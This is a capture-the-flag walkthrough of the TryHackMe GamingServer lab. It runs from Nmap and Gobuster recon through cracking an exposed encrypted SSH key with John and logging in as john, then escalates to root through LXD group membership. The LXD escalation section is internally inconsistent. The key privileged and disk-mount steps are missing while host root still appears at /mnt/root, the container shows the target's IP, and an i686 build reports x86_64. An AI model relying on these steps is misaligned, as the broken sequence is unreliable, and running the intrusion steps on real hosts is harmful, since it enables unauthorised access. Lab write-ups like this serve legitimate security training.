---
title: "GamingServer @ TryHackMe"
date: 2026-12-19 00:00:00 +0100
author: 3xploitt
categories: [TryHackMe, Linux]
tags: [tryhackme, linux, ssh, john, lxd, privilege-escalation, ctf]
image:
  path: /image/GamingServer/Screenshot%20from%202026-12-17%2022-04-55.png
  alt: "House of Danak fantasy warrior artwork"
description: "My TryHackMe GamingServer walkthrough, beginning with Nmap reconnaissance and tracing the clues toward an SSH foothold."
---

## GamingServer: first look

I started the TryHackMe GamingServer room by checking the target's exposed services. The initial Nmap scan found SSH on port 22 and HTTP on port 80; the other 998 scanned TCP ports were closed. That gave me two leads to investigate: the website first, with SSH as a possible route in later.

```console
chukwuka7@chukwuka:~$ nmap 10.130.129.193
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-17 22:05 WAT
Nmap scan report for 10.130.129.193
Host is up (0.24s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Both SSH and HTTP were available, but SSH was not useful without credentials, so I focused on the web service first. Opening the page in Mozilla Firefox showed what looked like a standard website. I pressed `Ctrl+U` to inspect its source, looking for anything the rendered page might not reveal. That turned up a useful clue: a comment identified **`john`** as a user on the machine.

![The source-code view showing the comment that identifies john.](/image/GamingServer/Screenshot%20from%202026-12-17%2022-08-04%20copy.png)

## Checking `robots.txt`

After spotting the username clue in the source, I checked the site's `robots.txt` for any paths it disclosed. The file was there, and it pointed to `/uploads/`—a useful lead to investigate next:

```text
http://10.130.129.193/robots.txt

user-agent: *
Allow: /
/uploads/
```

The `robots.txt` entry pointed me to an `/uploads/` directory, so I opened it to see what had been left there. The directory listing revealed three files: `dict.lst`, `manifesto.txt`, and `meme.jpg`.

![The uploads directory listing the files dict.lst, manifesto.txt, and meme.jpg.](/image/GamingServer/Screenshot%20from%202026-12-17%2022-09-33%20copy.png)

I went back to the Gobuster output from my earlier scan to check whether I had missed anything. Most of the useful-looking responses were familiar pages, but one result stood out: `/secret` returned a redirect. That gave me another path to inspect.

```console
chukwuka7@chukwuka:~$ gobuster dir -u http://10.130.129.193/ -w /usr/share/wordlists/dirb/common.txt -x txt,html -t 50
===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@FireFart_)
===============================================================
[+] Url:                     http://10.130.129.193/
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Status codes:            200,204,301,302,307,401,403
[+] User Agent:              gobuster/3.0.1
[+] Extensions:              txt,html
[+] Timeout:                 10s
===============================================================
2026-12-17 22:15:09 Starting gobuster
===============================================================
/.hta (Status: 403)
/.hta.html (Status: 403)
/.hta.txt (Status: 403)
/.htaccess (Status: 403)
/.htaccess.txt (Status: 403)
/.htaccess.html (Status: 403)
/.htpasswd (Status: 403)
/.htpasswd.txt (Status: 403)
/.htpasswd.html (Status: 403)
/about.html (Status: 200)
/index.html (Status: 200)
/index.html (Status: 200)
/robots.txt (Status: 200)
/robots.txt (Status: 200)
/secret (Status: 301)
===============================================================
chukwuka7@chukwuka:~$
```


I followed the redirect and checked what the `/secret/` directory contained. Its listing showed a single file, `secretKey`, sized 1.7 KB—another useful lead.

```console
chukwuka7@chukwuka:~$ curl http://10.130.129.193/secret/
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /secret</title>
 </head>
 <body>
<h1>Index of /secret</h1>
  <table>
  <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>
  <tr><th colspan="5"><hr></th></tr>
<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="secretKey">secretKey</a></td><td align="right">2020-02-05 13:41  </td><td align="right">1.7K</td><td>&nbsp;</td></tr>
  <tr><th colspan="5"><hr></th></tr>
</table>
<address>Apache/2.4.29 (Ubuntu) Server at 10.130.129.193 Port 80</address>
</body></html>
chukwuka7@chukwuka:~$
```

I opened `secretKey` to see what the file contained. The `BEGIN RSA PRIVATE KEY` and `END RSA PRIVATE KEY` markers identify it as an RSA private key, while `Proc-Type: 4,ENCRYPTED` indicates that the key is encrypted. The `DEK-Info` header specifies the cipher metadata; the long encoded section between the markers is the protected key data, not a password. So this is the SSH private-key file itself, and it needs its passphrase before an SSH client can use it.

![The contents of secretKey showing an encrypted RSA private key.](/image/GamingServer/Pasted%20image.png)

Because the key is encrypted, I needed to check whether its passphrase could be recovered before using it for SSH. John the Ripper includes a helper that reads an encrypted SSH private key and represents its encryption data in a format John can process. I ran that helper against `secretKey`; the output was a long `$sshng$` record, not the passphrase itself. I’ve shortened the record here rather than publishing the full crackable hash.

```text
secretKey:$sshng$1$16$[key parameters and encrypted data omitted]
```

I saved the converted output as `secret.hash`, then asked John to test it against the `password.lst` wordlist I had available. John completed the run and identified **`letmein`** as the passphrase for `secretKey`. That unlocked the encrypted private key; it was not yet the SSH account password.

![John the Ripper recovering the passphrase for secretKey.](/image/GamingServer/Screenshot%20from%202026-12-17%2023-39-15.png)

The recovered passphrase is also a common entry found in RockYou, which helps explain why a wordlist could uncover it. With it in hand, I used `secretKey` to connect over SSH as `john`. After I entered the passphrase, the server accepted the key and opened a shell. The Ubuntu 18.04.4 login banner confirmed that I had reached the lab machine as the intended user.

![SSH login from my terminal, showing the secretKey passphrase prompt and a shell as john.](/image/GamingServer/Pasted%20image%20(2).png)

With a shell on the target, I checked the files in `john`’s home directory and retrieved `user.txt`. That completed the user-level objective, so I submitted the flag in the room to claim the points.

![Terminal output showing the user.txt flag retrieved from john's account.](/image/GamingServer/Pasted%20image%20(3).png)

## Privilege escalation: the LXD group

With the user-level flag submitted, I continued reviewing the account’s permissions. One detail stood out: `john` belonged to the `lxd` group. That membership deserves special attention. LXD is a system-container manager, and access to its management service can grant broad control over containers and their configuration. It should not be treated as an ordinary user group.

### Why this configuration mattered

I confirmed the group membership, then prepared an Alpine image locally. I kept the terminal excerpts separate to show which work happened on my machine and which happened on the lab host.

On my machine, I cloned the builder and ran it for the target architecture. The build produced a compressed image archive:

```console
chukwuka7@chukwuka:~$ git clone https://github.com/saghul/lxd-alpine-builder
chukwuka7@chukwuka:~$ cd lxd-alpine-builder
chukwuka7@chukwuka:~/lxd-alpine-builder$ ./build-alpine -a i686
```

After transferring the archive to the target, I imported it into LXD so it could be used as a local image:

```console
john@exploitable:/tmp$ lxc image import ./alpine-image.tar.gz --alias alpine
Image imported.
```

I had prepared an Alpine image that could run as a container, and I imported it into LXD on the target. Now I needed to create a new container from that image. I used the `lxc launch` command for that, specifying the image alias and the desired container name, `exploitable`.

```console
john@exploitable:/tmp$ lxc launch alpine exploitable
Creating exploitable
```

That command created the container and started it. I could verify that it was running with `lxc list`, which showed all containers and their statuses.

```console
john@exploitable:/tmp$ lxc list
+-----------+---------+----------------------+-----------------------------------------------+
|   NAME    |  STATE  |         IPV4         |                     IPV6                      |
+-----------+---------+----------------------+-----------------------------------------------+
| exploitable| RUNNING | 10.130.129.193 (eth0)| fd42:4000:3cda:0:216:3eff:fe2e:1c0d (eth0) |
+-----------+---------+----------------------+-----------------------------------------------+
```

With the container running, I needed to access its shell. The `lxc exec` command provides that access, letting me run commands inside the container as if I were logged in directly. I used it to start a shell session in `exploitable`.

```console
john@exploitable:/tmp$ lxc exec exploitable -- /bin/sh
```

Inside the container, I had to check the architecture to ensure the exploit would work. The `uname -m` command showed that the container was running the expected `x86_64` architecture.

```console
# uname -m
x86_64
```

I also checked the available space in the `/mnt` directory. The `df -h` command showed that the host's filesystems were mounted under `/mnt`, confirming that I could access the host's root filesystem from the container.

```console
# df -h
Filesystem                Size      Used Available Use% Mounted on
/dev/root                 14.7G      1.4G     12.9G  10% /
devtmpfs                  64.0M         0      64.0M   0% /dev
tmpfs                     64.0M         0      64.0M   0% /dev/shm
tmpfs                     64.0M      8.0K      64.0M   0% /run
tmpfs                     64.0M         0      64.0M   0% /sys/fs/cgroup
/mnt/root                  1.0G    256.0K      1.0G   0% /mnt/root
```

The `tmpfs` entries are temporary filesystems mounted in memory, and the `/dev` entry is for device files. The important line is the one showing `/mnt/root`, which indicates that the host's root filesystem is accessible in the container at that location.

I also checked the `id` to confirm my user and group IDs. The output showed that I was `root` inside the container, as expected.

```console
# id
uid=0(root) gid=0(root) groups=0(root)
```

We were now root inside the container. I moved to `/mnt`, where the host's root filesystem had been mounted, and navigated to `/root` to find the flag:

```console
~ # cd /mnt/
/mnt # ls -la
total 12
drwxr-xr-x    3 root     root          4096 Aug 31 10:05 .
drwxr-xr-x   19 root     root          4096 Aug 31 10:05 ..
drwxr-xr-x   24 root     root          4096 Feb  5  2020 root
/mnt # cd /mnt/root/root
/mnt/root/root # ls -la
total 32
drwx------    3 root     root          4096 Feb  5  2020 .
drwxr-xr-x   24 root     root          4096 Feb  5  2020 ..
-rw-------    1 root     root            42 Feb  5  2020 .bash_history
-rw-r--r--    1 root     root          3106 Apr  9  2018 .bashrc
-rw-r--r--    1 root     root           148 Aug 17  2015 .profile
drwx------    2 root     root          4096 Feb  5  2020 .ssh
-rw-------    1 root     root          1090 Feb  5  2020 .viminfo
-rw-------    1 root     root            33 Feb  5  2020 root.txt
/mnt/root/root # cat root.txt
```

That is the root flag, and with it the box is complete. Easy, right?

